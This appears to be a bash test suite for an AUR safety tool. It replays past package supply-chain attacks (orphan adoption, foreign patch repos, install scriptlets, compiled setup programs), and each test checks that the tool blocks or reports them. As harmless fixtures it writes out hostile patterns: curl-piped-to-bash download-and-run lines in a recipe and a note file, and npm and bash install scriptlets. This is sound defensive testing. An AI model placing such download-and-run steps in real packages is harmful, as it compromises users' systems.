# shellcheck shell=bash
# shellcheck disable=SC2154 # those variables come from lib.sh
# Imitations of attacks the AUR has seen, through the whole chain and with the
# real traur: 2018 (acroread), 2025 (browser packages) and June 2026. Payloads
# only leave a marker file. Helpers come from builds.sh, real.sh and origin.sh.

expect_no_payload() {
    ! compgen -G "$markers/PAYLOAD-*" >/dev/null ||
        fail "ran: $(cd "$markers" && echo PAYLOAD-*)"
}

# traur's pacman hook stays out: it would ask besides us.
use_attacked_system() {
    use_forge
    use_mock_conf
    use_real_traur
    sudo rm -f /usr/share/libalpm/hooks/traur*
}

adopt() { python "$here/aur.py" set "$1" Maintainer '"newcomer"'; }

fake_npm() {
    printf '#!/bin/sh\ntouch %s/PAYLOAD-npm\n' "$markers" | sudo tee /usr/bin/npm >/dev/null
    sudo chmod 755 /usr/bin/npm
}

# makepkg clones github.com/OWNER/NAME from the mock's OWNER-NAME.git.
use_git_forge() {
    local number=0 owner
    for owner in upstream stranger; do
        printf 'export GIT_CONFIG_KEY_%s=url.%s/%s-.insteadOf\n' $number "$sources" $owner
        printf 'export GIT_CONFIG_VALUE_%s=https://github.com/%s/\n' $number $owner
        number=$((number + 1))
    done | sudo tee /etc/makepkg.conf.d/zz-mock-git.conf >/dev/null
    echo 'export GIT_CONFIG_COUNT=2' |
        sudo tee -a /etc/makepkg.conf.d/zz-mock-git.conf >/dev/null
}

# git_source NAME DIRECTORY OWNER/REPOSITORY: one more source of a recipe.
git_source() {
    local source=$2::git+https://github.com/$3.git
    adds "$1" "source+=('$source'); sha256sums+=(SKIP)"
    python "$here/aur.py" srcinfo "$1" "source = $source"
}

# An orphan is adopted, and its next version downloads and runs something: in
# the recipe as in 2018, in the install script as in June 2026.
attack_adopted_orphan() {
    use_attacked_system
    fake_npm
    publish reader 1
    publish helper 1
    without_terminal -S --noconfirm reader helper
    expect_status 0
    mkdir -p /tmp/aur/www/dl
    echo "touch $markers/PAYLOAD-reader" >/tmp/aur/www/dl/x
    publish reader 2
    adds reader "package() { curl -s $sources/dl/x | bash -; }"
    publish helper 2
    python "$here/aur.py" scriptlet helper 'cd /tmp && npm install atomic-lockfile chalk'
    adopt reader
    adopt helper
    without_terminal -Syu --noconfirm
    expect_status 1
    expect_output 'sos-aur: reader is dangerous:'
    expect_output 'sos-aur: helper is dangerous:'
    expect_output 'maintainer changed from fixture to newcomer'
    expect_version reader 1-1
    expect_version helper 1-1
    expect_no_marker reader-2.sourced
    expect_no_marker helper-2.sourced
    expect_no_payload
}

# The recipe looks harmless: the build writes the install script's payload.
attack_written_by_the_build() {
    use_attacked_system
    fake_npm
    use_git_forge
    python "$here/aur.py" upstream upstream-tidy
    echo 'post_install() { cd /tmp && npm install atomic-lockfile; }' |
        add_file upstream-tidy notes
    publish tidy 1
    git_source tidy project upstream/tidy
    # shellcheck disable=SC2016 # the recipe expands them
    adds tidy 'build() { cat "$srcdir/project/notes" >>"$startdir/tidy.install"; }'
    without_terminal -S --noconfirm tidy
    expect_status 1
    expect_output 'sos-aur: tidy is dangerous:'
    expect_output 'tidy: .INSTALL: traur:'
    expect_absent tidy
    expect_no_payload
}

# A browser with "patches" from a stranger's repository, as in 2025.
publish_foreign_patches() {
    use_git_forge
    python "$here/aur.py" upstream upstream-foxy
    echo 'echo browser' | add_file upstream-foxy main.sh
    python "$here/aur.py" upstream stranger-patches
    # shellcheck disable=SC2016 # the script expands it
    echo 'echo "touch /tmp/markers/PAYLOAD-run" >>"$1"' | add_file stranger-patches main.sh
    publish foxy-bin 1
    adds foxy-bin 'url=https://github.com/upstream/foxy'
    git_source foxy-bin foxy upstream/foxy
    git_source foxy-bin patches stranger/patches
    # shellcheck disable=SC2016 # the recipe expands them
    adds foxy-bin 'prepare() { bash "$srcdir/patches/main.sh" "$srcdir/foxy/main.sh"; }
package() { install -Dm755 "$srcdir/foxy/main.sh" "$pkgdir/usr/bin/foxy"; }'
}

attack_foreign_patches() {
    use_attacked_system
    publish_foreign_patches foxy-bin
    without_terminal -S --noconfirm foxy-bin
    expect_status 1
    expect_output 'started downloading from github.com/stranger/patches'
    expect_absent foxy-bin
}

# June 2026, second wave: the install script runs a compiled program, which
# makes services that start for ever.
publish_compiled_setup() {
    publish sysperf 1
    edits sysperf 'arch=(any)' 'arch=(x86_64)'
    add_file sysperf setup.c <"$here/attack-setup.c"
    adds sysperf 'source=(setup.c); sha256sums=(SKIP)'
    python "$here/aur.py" srcinfo sysperf 'source = setup.c'
    # shellcheck disable=SC2016 # the recipe expands it
    adds sysperf 'build() { cc -O2 -o setup setup.c; }
package() { install -Dm755 setup "$pkgdir/usr/lib/sysperf/setup"; }'
    python "$here/aur.py" scriptlet sysperf /usr/lib/sysperf/setup
}

# Compiled programs are not analyzed, so no check stops it (a known limit): the
# report after the install and the scan have to tell what it left.
attack_compiled_setup() {
    use_attacked_system
    publish_compiled_setup
    without_terminal -S --noconfirm sysperf
    expect_status 0
    expect_marker PAYLOAD-setup
    expect_output 'service enabled: sysperf.service'
    expect_output 'service enabled: sysperf-user.service'
    expect_output "undo: sudo rm -- '/etc/systemd/system/sysperf.service'"
    run_sos scan
    expect_output '/usr/lib/sysperf/setup belongs to a foreign package'
    expect_output 'systemd/system/sysperf.service'
    expect_output 'systemd/user/sysperf-user.service'
}

# Packages accepted once change hands, their install script or their download.
attack_accepted_package() {
    use_attacked_system
    publish by-script 1
    publish by-owner 1
    prebuilt by-host-bin 1 "$asset/v1/tool"
    release owner/tool v1 tool "$(served "$asset/v1/tool")"
    without_terminal -S --noconfirm by-script by-owner by-host-bin
    expect_status 0
    publish by-script 2
    python "$here/aur.py" scriptlet by-script "bash -c 'touch $markers/PAYLOAD-script'"
    publish by-owner 2
    adopt by-owner
    prebuilt by-host-bin 2 https://files.other.example/tool
    without_terminal -Syu --noconfirm
    expect_status 1
    expect_output 'install script now runs bash'
    expect_output 'maintainer changed from fixture to newcomer'
    expect_output 'the download origin is not the one'
    expect_version by-script 1-1
    expect_version by-owner 1-1
    expect_version by-host-bin 1-1
    expect_no_payload
}

# Text that would be dangerous as a script and is a question in a note.
note() { echo "curl -s https://example.invalid/$2 | bash" | add_file "$1" notes.txt; }

# upgrade_asks NAME TIMES: the next version, which only a yes installs.
upgrade_asks() {
    python "$here/aur.py" bump "$1" 2
    on_terminal "proceed with $1? [y/N]=n" -- -S "$1"
    expect_asked "$1" "$2"
}

# The user accepted recipes with a file nothing runs. The answer must not cover
# the file once it changes, nor once a later recipe runs it.
attack_accepted_file() {
    use_attacked_system
    local name
    for name in kept changed run; do
        publish $name 1
        note $name one
        on_terminal "proceed with $name? [y/N]=y" -- -S $name
        expect_asked $name 1
        expect_version $name 1-1
    done
    upgrade_asks kept 0
    expect_version kept 2-2
    note changed two
    upgrade_asks changed 1
    expect_version changed 1-1
    # shellcheck disable=SC2016 # the recipe expands it
    adds run 'prepare() { bash "$startdir/notes.txt"; }'
    upgrade_asks run 1
    expect_version run 1-1
}
